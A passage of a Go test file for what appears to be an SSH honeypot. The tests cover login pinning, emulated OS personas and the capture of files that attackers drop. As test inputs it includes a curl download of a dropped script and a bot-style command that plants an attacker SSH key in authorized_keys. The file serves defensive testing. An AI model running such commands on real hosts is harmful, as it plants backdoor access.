package holodeck

import (
	"bytes"
	"io/fs"
	"path/filepath"
	"strings"
	"sync/atomic"
	"testing"
	"time"

	"github.com/tstromberg/confuSSHion/pkg/env"
	"github.com/tstromberg/confuSSHion/pkg/env/aix73"
	"github.com/tstromberg/confuSSHion/pkg/env/arcaos"
	"github.com/tstromberg/confuSSHion/pkg/env/debianriscv"
	"github.com/tstromberg/confuSSHion/pkg/env/fedora"
	"github.com/tstromberg/confuSSHion/pkg/env/freebsdamd64"
	"github.com/tstromberg/confuSSHion/pkg/env/haiku"
	"github.com/tstromberg/confuSSHion/pkg/env/inferno"
	"github.com/tstromberg/confuSSHion/pkg/env/netbsdvax"
	"github.com/tstromberg/confuSSHion/pkg/env/netlinkgpon"
	"github.com/tstromberg/confuSSHion/pkg/env/openbsdarm64"
	"github.com/tstromberg/confuSSHion/pkg/env/openeuler"
	"github.com/tstromberg/confuSSHion/pkg/env/openvms"
	"github.com/tstromberg/confuSSHion/pkg/env/openwrt"
	"github.com/tstromberg/confuSSHion/pkg/env/plan9"
	"github.com/tstromberg/confuSSHion/pkg/env/solaris11"
	"github.com/tstromberg/confuSSHion/pkg/env/ubuntuamd64"
	"github.com/tstromberg/confuSSHion/pkg/env/ultrix"
	"github.com/tstromberg/confuSSHion/pkg/env/windows11"
	"github.com/tstromberg/confuSSHion/pkg/leak"
	"github.com/tstromberg/confuSSHion/pkg/shell"
	"github.com/tstromberg/confuSSHion/pkg/store"
	"github.com/tstromberg/confuSSHion/pkg/vfs"
)

func TestHostIP(t *testing.T) {
	tests := []struct {
		in, want string
	}{
		{"192.0.2.10:54321", "192.0.2.10"},
		{"[2001:db8::1]:2222", "2001:db8::1"},
		{"::1", "::1"},
	}
	for _, tt := range tests {
		if got := hostIP(tt.in); got != tt.want {
			t.Errorf("hostIP(%q) = %q, want %q", tt.in, got, tt.want)
		}
	}
}

func TestStockExecutableCopyIsNotCaptured(t *testing.T) {
	persona, err := netlinkgpon.New(nil, netlinkgpon.Config{})
	if err != nil {
		t.Fatal(err)
	}
	ctx := t.Context()
	var captures []string
	h := New(Config{
		Env: persona,
		OnSample: func(p, _ string, _, _ []byte) {
			captures = append(captures, p)
		},
	})
	sess := &store.Session{SID: "stock-copy", RemoteIP: "192.0.2.123"}
	fsys := &vfs.FS{Base: persona.Base, Over: h.overlayFor(ctx, sess.RemoteIP), User: "root", Group: "root"}
	h.bindSessionSampleHooks(ctx, fsys, sess)
	sh := shell.New(fsys, 1200, "/tmp", persona.InitialEnv("root"))
	sh.Cmds = persona.Commands()
	cmd := "cat /bin/busybox > /tmp/copy"
	h.setActiveCmd(sess.SID, cmd)
	if status := sh.RunCommand(ctx, cmd); status != 0 {
		t.Fatalf("copy command status = %d", status)
	}
	stock, err := fsys.ReadFile("/tmp/copy")
	if err != nil || len(stock) == 0 || len(captures) != 0 {
		t.Fatalf("read copied data = %d bytes, error = %v, captures = %v", len(stock), err, captures)
	}
	changed := bytes.Clone(stock)
	changed[len(changed)-1] ^= 1
	if err := fsys.WriteFile("/tmp/changed", changed, 0o644, false); err != nil {
		t.Fatal(err)
	}
	if len(captures) != 1 || captures[0] != "/tmp/changed" {
		t.Fatalf("captures = %v, want /tmp/changed", captures)
	}
}

func TestOverlayPersistenceAndSampleCapture(t *testing.T) {
	ctx := t.Context()
	dbPath := filepath.Join(t.TempDir(), "state.db")
	st, err := store.Open(ctx, dbPath)
	if err != nil {
		t.Fatal(err)
	}
	defer func() {
		if err := st.Close(); err != nil {
			t.Error(err)
		}
	}()

	solEnv, err := solaris11.New(map[string]*vfs.Node{
		"/":    {Mode: fs.ModeDir | 0o755, Owner: "root", Group: "sys", Size: 512},
		"/tmp": {Mode: fs.ModeDir | fs.ModeSticky | 0o777, Owner: "root", Group: "sys", Size: 512},
	}, solaris11.Config{Hostname: "t4-test"})
	if err != nil {
		t.Fatal(err)
	}

	type capturedSample struct {
		path string
		url  string
	}
	var captured []capturedSample
	h1 := New(Config{
		Store:   st,
		Solaris: solEnv,
		OnSample: func(p, srcURL string, _ []byte, _ []byte) {
			captured = append(captured, capturedSample{path: p, url: srcURL})
		},
	})

	const ip = "203.0.113.9"
	ov1 := h1.overlayFor(ctx, ip)
	fs1 := &vfs.FS{Base: solEnv.Base, Over: ov1, User: "root", Group: "root"}
	h1.bindSessionSampleHooks(ctx, fs1, &store.Session{SID: "sess-drop", RemoteIP: ip})
	h1.setActiveCmd("sess-drop", "echo short > /tmp/tiny")
	if err := fs1.WriteFile("/tmp/tiny", []byte("short"), 0o644, false); err != nil {
		t.Fatal(err)
	}
	payload := []byte("#!/bin/sh\necho dropped payload larger than thirty-two bytes\n")
	h1.setActiveCmd("sess-drop", "curl -LO https://example.com/drop.sh")
	if err := fs1.WriteFile("/tmp/drop.sh", payload, 0o755, false); err != nil {
		t.Fatal(err)
	}
	if len(captured) != 1 || captured[0].path != "/tmp/drop.sh" || captured[0].url != "https://example.com/drop.sh" {
		t.Errorf("captured = %+v, want [{/tmp/drop.sh https://example.com/drop.sh}] (<=32B skipped)", captured)
	}
	// Verify inbound SCP and SFTP derive peer provenance URLs.
	scpFS := &vfs.FS{Base: solEnv.Base, Over: ov1, User: "root", Group: "root"}
	h1.bindSessionSampleHooks(ctx, scpFS, &store.Session{SID: "sess-scp", RemoteIP: ip})
	h1.setActiveCmd("sess-scp", "scp -t /tmp/pushed.elf")
	if err := scpFS.WriteFile("/tmp/pushed.elf", payload, 0o755, false); err != nil {
		t.Fatal(err)
	}
	sftpFS := &vfs.FS{Base: solEnv.Base, Over: ov1, User: "root", Group: "root"}
	h1.bindSessionSampleHooks(ctx, sftpFS, &store.Session{SID: "sess-sftp", RemoteIP: ip})
	h1.setActiveCmd("sess-sftp", "sftp")
	if err := sftpFS.WriteFile("/tmp/sftp.elf", payload, 0o755, false); err != nil {
		t.Fatal(err)
	}
	if len(captured) != 3 ||
		captured[1].url != "scp://203.0.113.9/tmp/pushed.elf" ||
		captured[2].url != "sftp://203.0.113.9/tmp/sftp.elf" {
		t.Errorf("captured with scp/sftp = %+v", captured)
	}

	// Read through each login while the other commands are still active.
	h1.setActiveCmd("sess-drop", "file /tmp/drop.sh")
	if _, err := fs1.ReadFile("/tmp/drop.sh"); err != nil {
		t.Fatal(err)
	}
	if _, err := sftpFS.ReadFile("/tmp/drop.sh"); err != nil {
		t.Fatal(err)
	}
	h1.clearActiveCmd("sess-sftp")
	if _, err := fs1.ReadFile("/tmp/drop.sh"); err != nil {
		t.Fatal(err)
	}
	sftpRefs, err := st.ListSampleRefsBySession(ctx, "sess-sftp")
	if err != nil {
		t.Fatal(err)
	}
	if len(sftpRefs) != 2 || sftpRefs[1].Op != "read" || sftpRefs[1].Command != "sftp" {
		t.Fatalf("SFTP refs = %+v, want one write and one attributed read", sftpRefs)
	}

	refs, err := st.ListSampleRefsBySession(ctx, "sess-drop")
	if err != nil {
		t.Fatal(err)
	}
	if len(refs) != 3 || refs[0].Op != "write" || refs[0].Command != "curl -LO https://example.com/drop.sh" ||
		refs[1].Op != "read" || refs[1].Command != "file /tmp/drop.sh" ||
		refs[2].Op != "read" || refs[2].Command != refs[1].Command {
		t.Errorf("sample refs = %+v, want one write and two attributed reads", refs)
	}

	// Simulate server restart: a fresh Holodeck on the same SQLite DB restores the overlay.
	h2 := New(Config{Store: st, Solaris: solEnv})
	ov2 := h2.overlayFor(ctx, "203.0.113.9")
	fs2 := &vfs.FS{Base: solEnv.Base, Over: ov2, User: "root", Group: "root"}
	got, err := fs2.ReadFile("/tmp/drop.sh")
	if err != nil || !bytes.Equal(got, payload) {
		t.Errorf("restored /tmp/drop.sh = %q, %v", got, err)
	}
}

// echo >> .k builds one script from several appends. Until something reads it,
// replaces it, or the session ends, only the latest bytes are kept.
func TestAppendWithoutReadStoresFinalPayload(t *testing.T) {
	ctx := t.Context()
	dbPath := filepath.Join(t.TempDir(), "state.db")
	st, err := store.Open(ctx, dbPath)
	if err != nil {
		t.Fatal(err)
	}
	t.Cleanup(func() {
		if err := st.Close(); err != nil {
			t.Error(err)
		}
	})
	solEnv, err := solaris11.New(map[string]*vfs.Node{
		"/":    {Mode: fs.ModeDir | 0o755, Owner: "root", Group: "sys", Size: 512},
		"/tmp": {Mode: fs.ModeDir | fs.ModeSticky | 0o777, Owner: "root", Group: "sys", Size: 512},
	}, solaris11.Config{Hostname: "t4-test"})
	if err != nil {
		t.Fatal(err)
	}

	const ip = "203.0.113.40"
	var captured [][]byte
	h := New(Config{
		Store:   st,
		Solaris: solEnv,
		OnSample: func(_ string, _ string, _ []byte, data []byte) {
			captured = append(captured, bytes.Clone(data))
		},
	})
	ov := h.overlayFor(ctx, ip)
	fsys := &vfs.FS{Base: solEnv.Base, Over: ov, User: "root", Group: "root"}
	h.bindSessionSampleHooks(ctx, fsys, &store.Session{SID: "sess-asm", RemoteIP: ip})
	sh := shell.New(fsys, 80, "/tmp", nil)
	var out, errBuf bytes.Buffer
	sh.Stdout, sh.Stderr = &out, &errBuf

	const (
		first  = `echo 'aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa-one' > /tmp/.k`
		second = `echo 'bbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbb-two' >> /tmp/.k`
	)
	h.setActiveCmd("sess-asm", first)
	if code := sh.RunCommand(ctx, first); code != 0 {
		t.Fatalf("first append status %d stderr %q", code, errBuf.String())
	}
	h.setActiveCmd("sess-asm", second)
	if code := sh.RunCommand(ctx, second); code != 0 {
		t.Fatalf("second append status %d stderr %q", code, errBuf.String())
	}
	if len(captured) != 0 {
		t.Fatalf("stored %d intermediary appends, want none", len(captured))
	}

	const readCmd = `sh /tmp/.k`
	h.setActiveCmd("sess-asm", readCmd)
	want, err := fsys.ReadFile("/tmp/.k")
	if err != nil {
		t.Fatal(err)
	}
	// ReadFile above stored the assembly. A second read must not store it again.
	if len(captured) != 1 || !bytes.Equal(captured[0], want) {
		t.Fatalf("captured %#v, want the assembled file %q", captured, want)
	}
	if _, err := fsys.ReadFile("/tmp/.k"); err != nil {
		t.Fatal(err)
	}
	if len(captured) != 1 {
		t.Fatalf("second read stored another sample: %d", len(captured))
	}
	refs, err := st.ListSampleRefsBySession(ctx, "sess-asm")
	if err != nil {
		t.Fatal(err)
	}
	if len(refs) != 3 || refs[0].Op != "write" || refs[0].Command != second ||
		refs[1].Op != "read" || refs[1].Command != readCmd || refs[2].Op != "read" {
		t.Fatalf("sample refs = %+v, want the final append as the write and two reads", refs)
	}

	// Nobody read this one. Session end keeps a single copy of the final bytes.
	h.bindSessionSampleHooks(ctx, fsys, &store.Session{SID: "sess-flush", RemoteIP: ip})
	h.setActiveCmd("sess-flush", `echo leftover >> /tmp/.m`)
	left := []byte("leftover payload that is longer than thirty-two bytes\n")
	more := []byte("and the rest of the assembled script\n")
	if err := fsys.WriteFile("/tmp/.m", left, 0o644, true); err != nil {
		t.Fatal(err)
	}
	if err := fsys.WriteFile("/tmp/.m", more, 0o644, true); err != nil {
		t.Fatal(err)
	}
	if len(captured) != 1 {
		t.Fatalf("flush target stored early: %d samples", len(captured))
	}
	h.flushAppends(ctx, ip)
	final := append(append([]byte(nil), left...), more...)
	if len(captured) != 2 || !bytes.Equal(captured[1], final) {
		t.Fatalf("flushed %#v, want %q", captured, final)
	}

	// Truncating and writing a new body finishes the previous assembly.
	h.bindSessionSampleHooks(ctx, fsys, &store.Session{SID: "sess-replace", RemoteIP: ip})
	h.setActiveCmd("sess-replace", `echo restart > /tmp/.n`)
	body := bytes.Repeat([]byte("c"), 40)
	if err := fsys.WriteFile("/tmp/.n", body, 0o644, true); err != nil {
		t.Fatal(err)
	}
	if len(captured) != 2 {
		t.Fatalf("fresh append stored early: %d samples", len(captured))
	}
	restart := []byte("a different script body, still past the sample minimum\n")
	if err := fsys.WriteFile("/tmp/.n", nil, 0o644, false); err != nil {
		t.Fatal(err)
	}
	if err := fsys.WriteFile("/tmp/.n", restart, 0o644, true); err != nil {
		t.Fatal(err)
	}
	if len(captured) != 3 || !bytes.Equal(captured[2], body) {
		t.Fatalf("replaced assembly = %#v, want %q", captured, body)
	}
	h.flushAppends(ctx, ip)
	if len(captured) != 4 || !bytes.Equal(captured[3], restart) {
		t.Fatalf("new assembly = %#v, want %q", captured, restart)
	}
}

func TestUnknownELFArchitectureRejection(t *testing.T) {
	solEnv, err := solaris11.New(map[string]*vfs.Node{
		"/":    {Mode: fs.ModeDir | 0o755, Owner: "root", Group: "sys", Size: 512},
		"/tmp": {Mode: fs.ModeDir | fs.ModeSticky | 0o777, Owner: "root", Group: "sys", Size: 512},
	}, solaris11.Config{Hostname: "t4-test"})
	if err != nil {
		t.Fatal(err)
	}
	h := New(Config{Solaris: solEnv})
	fsys := &vfs.FS{Base: solEnv.Base, Over: vfs.NewOverlay(nil), User: "root", Group: "root"}

	// Construct a minimal little-endian x86_64 ELF header (EM_X86_64 = 62).
	x86ELF := make([]byte, 32)
	copy(x86ELF, "\x7fELF\x02\x01\x01")
	x86ELF[16] = 2  // ET_EXEC
	x86ELF[18] = 62 // EM_X86_64
	if err := fsys.WriteFile("/tmp/linux_bot", x86ELF, 0o755, false); err != nil {
		t.Fatal(err)
	}

	var stderr bytes.Buffer
	sh := shell.New(fsys, 100, "/tmp", nil)
	var calls atomic.Int32
	proc := &shell.Proc{
		Sh:     sh,
		Path:   "/tmp/linux_bot",
		Args:   []string{"./linux_bot"},
		Stderr: &stderr,
	}
	status := h.handleUnknownProgram(t.Context(), nil, proc, &calls)
	if status != 126 || !bytes.Contains(stderr.Bytes(), []byte("cannot execute binary file")) {
		t.Errorf("non-SPARC ELF status=%d stderr=%q, want 126 + cannot execute binary file", status, stderr.String())
	}
	if calls.Load() != 0 {
		t.Errorf("non-SPARC ELF triggered %d LLM calls, want 0", calls.Load())
	}
}

func TestShouldAcceptSecretAndClaimAuthSession(t *testing.T) {
	ctx := t.Context()
	dbPath := filepath.Join(t.TempDir(), "auth.db")
	st, err := store.Open(ctx, dbPath)
	if err != nil {
		t.Fatal(err)
	}
	defer func() {
		if cErr := st.Close(); cErr != nil {
			t.Error(cErr)
		}
	}()

	h := New(Config{Store: st, AuthRejectFirst: 2})

	if ok, reason := h.shouldAcceptSecret(ctx, "198.51.100.1", "root", ""); ok || reason != "empty password" {
		t.Errorf("empty password = (%t, %q), want (false, empty password)", ok, reason)
	}
	if ok, _ := h.shouldAcceptSecret(ctx, "198.51.100.1", "pakchoi", "pass1"); ok {
		t.Error("attempt 1 should be rejected")
	}
	if ok, _ := h.shouldAcceptSecret(ctx, "198.51.100.1", "admin", "pass2"); ok {
		t.Error("attempt 2 should be rejected")
	}
	// First accepted login locks 198.51.100.1 to "ops".
	if ok, reason := h.shouldAcceptSecret(ctx, "198.51.100.1", "ops", "pass3"); !ok || reason != "" {
		t.Errorf("attempt 3 = (%t, %q), want (true, \"\")", ok, reason)
	}
	// Record in store as PasswordHandler does, to verify restart persistence.
	if err := st.RecordAuth(ctx, &store.AuthAttempt{
		SID: "s1", RemoteIP: "198.51.100.1", User: "ops", Method: "password", Secret: "pass3", Accepted: true,
	}); err != nil {
		t.Fatal(err)
	}
	// Same IP with same user AND same password still succeeds.
	if ok, reason := h.shouldAcceptSecret(ctx, "198.51.100.1", "ops", "pass3"); !ok || reason != "" {
		t.Errorf("repeat same cred = (%t, %q), want (true, \"\")", ok, reason)
	}
	// Same IP with same user but WRONG password must be rejected.
	if ok, reason := h.shouldAcceptSecret(ctx, "198.51.100.1", "ops", "otherpass"); ok ||
		!strings.Contains(reason, `ip 198.51.100.1 pinned to ops:"pass3" (password`) ||
		!strings.HasSuffix(reason, ": wrong password") {
		t.Errorf("wrong password for locked user = (%t, %q), want specific pin + wrong password", ok, reason)
	}
	// Same IP with a different username must be rejected.
	if ok, reason := h.shouldAcceptSecret(ctx, "198.51.100.1", "root", "toor"); ok ||
		!strings.Contains(reason, `ip 198.51.100.1 pinned to ops:"pass3" (password`) ||
		!strings.HasSuffix(reason, ": wrong user") {
		t.Errorf("different user from locked IP = (%t, %q), want specific pin + wrong user", ok, reason)
	}
	// Fresh Holodeck instance on the same SQLite DB must preserve the (user, secret) lock across restarts.
	h2 := New(Config{Store: st, AuthBehavior: AuthFirst})
	if ok, reason := h2.shouldAcceptSecret(ctx, "198.51.100.1", "root", "toor"); ok ||
		!strings.Contains(reason, `ip 198.51.100.1 pinned to ops:"pass3" (password`) ||
		!strings.HasSuffix(reason, ": wrong user") {
		t.Errorf("after restart different user = (%t, %q), want specific pin + wrong user", ok, reason)
	}
	if ok, reason := h2.shouldAcceptSecret(ctx, "198.51.100.1", "ops", "wrong"); ok ||
		!strings.Contains(reason, `ip 198.51.100.1 pinned to ops:"pass3" (password`) ||
		!strings.HasSuffix(reason, ": wrong password") {
		t.Errorf("after restart wrong password = (%t, %q), want specific pin + wrong password", ok, reason)
	}
	if ok, reason := h2.shouldAcceptSecret(ctx, "198.51.100.1", "ops", "pass3"); !ok || reason != "" {
		t.Errorf("after restart locked cred = (%t, %q), want (true, \"\")", ok, reason)
	}
	// A different IP is unaffected and can lock to its own credential on attempt 1.
	if ok, reason := h2.shouldAcceptSecret(ctx, "198.51.100.2", "admin", "pw"); !ok || reason != "" {
		t.Errorf("different IP = (%t, %q), want (true, \"\")", ok, reason)
	}

	h.setAuthRecord("abcdef0123456789", &authRecord{method: "password", clientVersion: "SSH-2.0-Go"})
	sid1, rec1 := h.claimAuthSession("abcdef0123456789")
	sid2, rec2 := h.claimAuthSession("abcdef0123456789")
	if sid1 != "abcdef012345" || sid2 != "abcdef012345-2" {
		t.Errorf("claimed SIDs = (%q, %q), want (abcdef012345, abcdef012345-2)", sid1, sid2)
	}
	if rec1 == nil || rec2 == nil || rec1.method != "password" || rec2.method != "password" {
		t.Errorf("claimed auth records = (%+v, %+v), want password on both", rec1, rec2)
	}

	if got := previewText("hello world", 5); got != "hello..." {
		t.Errorf("previewText = %q, want hello...", got)
	}
}

func TestAuthBehaviors(t *testing.T) {
	ctx := t.Context()

	// ResolveAuthBehavior validates auto, concrete modes, and rejects invalid input.
	resolved, err := ResolveAuthBehavior("auto")
	if err != nil {
		t.Fatalf("ResolveAuthBehavior(auto): %v", err)
	}
	switch resolved {
	case AuthFirst, AuthSecond, AuthThird, AuthCanary, AuthPubKey:
	default:
		t.Fatalf("unexpected auto behavior %q", resolved)
	}
	if _, err := ResolveAuthBehavior("invalid-mode"); err == nil {
		t.Error("expected error for invalid auth behavior")
	}

	// AuthSecond rejects attempt 1 and accepts attempt 2.
	hSecond := New(Config{AuthBehavior: AuthSecond})
	if ok, _ := hSecond.shouldAcceptSecret(ctx, "203.0.113.11", "root", "p1"); ok {
		t.Error("AuthSecond should reject attempt 1")
	}
	if ok, reason := hSecond.shouldAcceptSecret(ctx, "203.0.113.11", "root", "p2"); !ok || reason != "" {
		t.Errorf("AuthSecond attempt 2 = (%t, %q), want accepted", ok, reason)
	}

	// AuthThird rejects attempts 1 and 2 and accepts attempt 3.
	hThird := New(Config{AuthBehavior: AuthThird})
	if ok, _ := hThird.shouldAcceptSecret(ctx, "203.0.113.12", "root", "p1"); ok {
		t.Error("AuthThird should reject attempt 1")
	}
	if ok, _ := hThird.shouldAcceptSecret(ctx, "203.0.113.12", "root", "p2"); ok {
		t.Error("AuthThird should reject attempt 2")
	}
	if ok, reason := hThird.shouldAcceptSecret(ctx, "203.0.113.12", "root", "p3"); !ok || reason != "" {
		t.Errorf("AuthThird attempt 3 = (%t, %q), want accepted", ok, reason)
	}

	// AuthFirst accepts attempt 1 immediately and locks (user, password).
	hFirst := New(Config{AuthBehavior: AuthFirst})
	if ok, _ := hFirst.shouldAcceptSecret(ctx, "203.0.113.10", "pakchoi", ""); ok {
		t.Error("AuthFirst should reject empty password")
	}
	if ok, reason := hFirst.shouldAcceptSecret(ctx, "203.0.113.10", "pakchoi", "secret1"); !ok || reason != "" {
		t.Errorf("AuthFirst attempt 1 = (%t, %q), want (true, \"\")", ok, reason)
	}
	if ok, _ := hFirst.shouldAcceptSecret(ctx, "203.0.113.10", "pakchoi", "secret2"); ok {
		t.Error("AuthFirst should reject different password for locked user")
	}

	// AuthCanary accepts attempt 1 for realistic usernames and persona interactive users,
	// but rejects unknown/canary usernames on attempt 1 (accepting on retry).
	solEnv, err := solaris11.New(map[string]*vfs.Node{
		"/": {Mode: fs.ModeDir | 0o755, Owner: "root", Group: "sys", Size: 512},
	}, solaris11.Config{Hostname: "t4-test"})
	if err != nil {
		t.Fatal(err)
	}
	hCanary := New(Config{Env: solEnv, AuthBehavior: AuthCanary})
	if ok, reason := hCanary.shouldAcceptSecret(ctx, "203.0.113.20", "root", "toor"); !ok || reason != "" {
		t.Errorf("AuthCanary root attempt 1 = (%t, %q), want accepted", ok, reason)
	}
	if ok, reason := hCanary.shouldAcceptSecret(ctx, "203.0.113.21", "jwalsh", "pw"); !ok || reason != "" {
		t.Errorf("AuthCanary persona user jwalsh attempt 1 = (%t, %q), want accepted", ok, reason)
	}
	if ok, reason := hCanary.shouldAcceptSecret(ctx, "203.0.113.25", "oracle", "oracle123"); !ok || reason != "" {
		t.Errorf("AuthCanary persona user oracle attempt 1 = (%t, %q), want accepted", ok, reason)
	}
	if ok, _ := hCanary.shouldAcceptSecret(ctx, "203.0.113.22", "pakchoi", "canary123"); ok {
		t.Error("AuthCanary should reject unknown username pakchoi on attempt 1")
	}
	if ok, reason := hCanary.shouldAcceptSecret(ctx, "203.0.113.22", "pakchoi", "realpass"); !ok || reason != "" {
		t.Errorf("AuthCanary unknown username attempt 2 = (%t, %q), want accepted", ok, reason)
	}

	// AuthPubKey locks IP to first accepted (user, pubkey) and rejects other keys/passwords.
	hPub := New(Config{AuthBehavior: AuthPubKey})
	if !hPub.acceptAnyPubKey {
		t.Fatal("AuthPubKey should enable acceptAnyPubKey")
	}
	if ok, reason := hPub.checkOrClaimCred(ctx, "203.0.113.30", "root", "publickey", "ssh-ed25519 KEY1"); !ok || reason != "" {
		t.Errorf("AuthPubKey first key = (%t, %q), want accepted", ok, reason)
	}
	if ok, _ := hPub.checkOrClaimCred(ctx, "203.0.113.30", "root", "publickey", "ssh-ed25519 KEY2"); ok {
		t.Error("AuthPubKey should reject second key from locked IP")
	}
	if ok, _ := hPub.shouldAcceptSecret(ctx, "203.0.113.30", "root", "toor"); ok {
		t.Error("AuthPubKey should reject password login for IP locked to publickey")
	}
	if ok, reason := hPub.checkOrClaimCred(ctx, "203.0.113.30", "root", "publickey", "ssh-ed25519 KEY1"); !ok || reason != "" {
		t.Errorf("AuthPubKey repeat same key = (%t, %q), want accepted", ok, reason)
	}
}

func TestEnsureSessionHomeForUnknownUser(t *testing.T) {
	uEnv, err := ubuntuamd64.New(nil, ubuntuamd64.Config{})
	if err != nil {
		t.Fatalf("ubuntuamd64.New: %v", err)
	}
	over := vfs.NewOverlay(nil)
	usr, ok := uEnv.LookupPersonaUser("claude")
	if ok {
		t.Fatalf("expected claude to be unknown persona user")
	}
	home := ensureSessionHome(uEnv.Info().Base, over, usr, ok)
	if home != "/home/claude" {
		t.Fatalf("ensureSessionHome(claude) = %q, want /home/claude", home)
	}
	fsys := &vfs.FS{Base: uEnv.Info().Base, Over: over, User: usr.Name, Group: usr.Group}
	initEnv := uEnv.InitialEnv(usr.Name)
	initEnv["HOME"] = home
	initEnv["PWD"] = home
	var outBuf, errBuf bytes.Buffer
	sh := shell.New(fsys, 1200, home, initEnv)
	sh.Cmds = uEnv.Commands()
	sh.Stdout = &outBuf
	sh.Stderr = &errBuf
	cmd := `cd ~ && rm -rf .ssh && mkdir .ssh && echo "ssh-rsa AAAAB3NzaC1yc2EAAAABJQ== mdrfckr">>.ssh/authorized_keys && chmod -R go= ~/.ssh && cd ~`
	if code := sh.RunCommand(t.Context(), cmd); code != 0 || errBuf.String() != "" {
		t.Fatalf("bot ssh key install as claude => code=%d stderr=%q", code, errBuf.String())
	}
	data, err := fsys.ReadFile("/home/claude/.ssh/authorized_keys")
	if err != nil || !strings.Contains(string(data), "mdrfckr") {
		t.Fatalf("authorized_keys = %q, err = %v", data, err)
	}
}

func TestAllPersonasHaveGuessableAndDynamicLogins(t *testing.T) {
	type personaCase struct {
		build         func() (env.Persona, error)
		builtinUsers  []string
		wantDynHome   string
		wantPasswd    string
		wantPasswdSub string
		verifyWinNet  bool
		verifyVMSLog  bool
	}
	cases := map[string]personaCase{
		"ubuntu-amd64": {
			build:         func() (env.Persona, error) { return ubuntuamd64.New(nil, ubuntuamd64.Config{}) },
			builtinUsers:  []string{"root", "ubuntu", "deploy"},
			wantDynHome:   "/home/claude",
			wantPasswd:    "/etc/passwd",
			wantPasswdSub: "claude:x:",
		},
		"debian-riscv": {
			build:         func() (env.Persona, error) { return debianriscv.New(nil, debianriscv.Config{}) },
			builtinUsers:  []string{"root", "debian", "deploy"},
			wantDynHome:   "/home/claude",
			wantPasswd:    "/etc/passwd",
			wantPasswdSub: "claude:x:",
		},
		"fedora": {
			build:         func() (env.Persona, error) { return fedora.New(nil, fedora.Config{}) },
			builtinUsers:  []string{"root", "fedora", "admin", "deploy"},
			wantDynHome:   "/home/claude",
			wantPasswd:    "/etc/passwd",
			wantPasswdSub: "claude:x:",
		},
		"openeuler-loongarch": {
			build:         func() (env.Persona, error) { return openeuler.New(nil, openeuler.Config{}) },
			builtinUsers:  []string{"root", "openeuler", "admin", "deploy"},
			wantDynHome:   "/home/claude",
			wantPasswd:    "/etc/passwd",
			wantPasswdSub: "claude:x:",
		},
		"openwrt": {
			build:         func() (env.Persona, error) { return openwrt.New(nil, openwrt.Config{}) },
			builtinUsers:  []string{"root", "admin"},
			wantDynHome:   "/home/claude",
			wantPasswd:    "/etc/passwd",
			wantPasswdSub: "claude:x:",
		},
		"freebsd-amd64": {
			build:         func() (env.Persona, error) { return freebsdamd64.New(nil, freebsdamd64.Config{}) },
			builtinUsers:  []string{"root", "admin", "deploy"},
			wantDynHome:   "/home/claude",
			wantPasswd:    "/etc/passwd",
			wantPasswdSub: "claude:*:",
		},
		"openbsd-arm64": {
			build:         func() (env.Persona, error) { return openbsdarm64.New(nil, openbsdarm64.Config{}) },
			builtinUsers:  []string{"root", "admin", "user"},
			wantDynHome:   "/home/claude",
			wantPasswd:    "/etc/passwd",
			wantPasswdSub: "claude:*:",
		},
		"netbsd-vax": {
			build:         func() (env.Persona, error) { return netbsdvax.New(nil, netbsdvax.Config{}) },
			builtinUsers:  []string{"root", "user", "test"},
			wantDynHome:   "/home/claude",
			wantPasswd:    "/etc/passwd",
			wantPasswdSub: "claude:*:",
		},
		"solaris11": {
			build: func() (env.Persona, error) {
				return solaris11.New(map[string]*vfs.Node{
					"/": {Mode: fs.ModeDir | 0o755, Owner: "root", Group: "sys", Size: 512},
				}, solaris11.Config{})
			},
			builtinUsers:  []string{"root", "oracle", "admin"},
			wantDynHome:   "/export/home/claude",
			wantPasswd:    "/etc/passwd",
			wantPasswdSub: "claude:x:",
		},
		"aix": {
			build:         func() (env.Persona, error) { return aix73.New(nil, aix73.Config{}) },
			builtinUsers:  []string{"root", "admin", "oracle", "guest"},
			wantDynHome:   "/home/claude",
			wantPasswd:    "/etc/passwd",
			wantPasswdSub: "claude:!:",
		},
		"windows11": {
			build:        func() (env.Persona, error) { return windows11.New(nil, windows11.Config{}) },
			builtinUsers: []string{"Administrator", "admin", "user"},
			wantDynHome:  "/C/Users/claude",
			verifyWinNet: true,
		},
		"windows-xp": {
			build:        func() (env.Persona, error) { return windows11.NewXP(nil, windows11.Config{}) },
			builtinUsers: []string{"Administrator", "admin", "ops"},
			wantDynHome:  "/C/Documents and Settings/claude",
			verifyWinNet: true,
		},
		"windows-server-2022": {
			build:        func() (env.Persona, error) { return windows11.NewServer2022(nil, windows11.Config{}) },
			builtinUsers: []string{"Administrator", "admin", "ops"},
			wantDynHome:  "/C/Users/claude",
			verifyWinNet: true,
		},
		"windows-server-2025": {
			build:        func() (env.Persona, error) { return windows11.NewServer2025(nil, windows11.Config{}) },
			builtinUsers: []string{"Administrator", "admin", "ops"},
			wantDynHome:  "/C/Users/claude",
			verifyWinNet: true,
		},
		"haiku": {
			build:         func() (env.Persona, error) { return haiku.New(nil, haiku.Config{}) },
			builtinUsers:  []string{"user", "admin", "root"},
			wantDynHome:   "/boot/home",
			wantPasswd:    "/boot/system/settings/etc/passwd",
			wantPasswdSub: "claude:x:",
		},
		"plan9": {
			build:        func() (env.Persona, error) { return plan9.New(nil, plan9.Config{}) },
			builtinUsers: []string{"glenda", "user", "admin"},
			wantDynHome:  "/usr/claude",
		},
		"inferno": {
			build:        func() (env.Persona, error) { return inferno.New(nil, inferno.Config{}) },
			builtinUsers: []string{"inferno", "root", "dbarrett", "akaur"},
			wantDynHome:  "/usr/claude",
		},
		"openvms": {
			build:        func() (env.Persona, error) { return openvms.New(nil, openvms.Config{}) },
			builtinUsers: []string{"SYSTEM", "ADMIN", "TEST", "admin"},
			wantDynHome:  "/DSA0/USERS/CLAUDE",
			verifyVMSLog: true,
		},
		"arcaos": {
			build:         func() (env.Persona, error) { return arcaos.New(nil, arcaos.Config{}) },
			builtinUsers:  []string{"root", "operator", "jkrueger"},
			wantDynHome:   "/home/claude",
			wantPasswd:    "/etc/passwd",
			wantPasswdSub: "claude:x:",
		},
		"ultrix": {
			build:         func() (env.Persona, error) { return ultrix.New(nil, ultrix.Config{}) },
			builtinUsers:  []string{"root", "user", "test"},
			wantDynHome:   "/usr/users/claude",
			wantPasswd:    "/etc/passwd",
			wantPasswdSub: "claude:",
		},
	}

	for name, tc := range cases {
		t.Run(name, func(t *testing.T) {
			verifyPersonaLoginsAndDynamicUser(t, name, tc.build, tc.builtinUsers, tc.wantDynHome, tc.wantPasswd, tc.wantPasswdSub, tc.verifyWinNet, tc.verifyVMSLog)
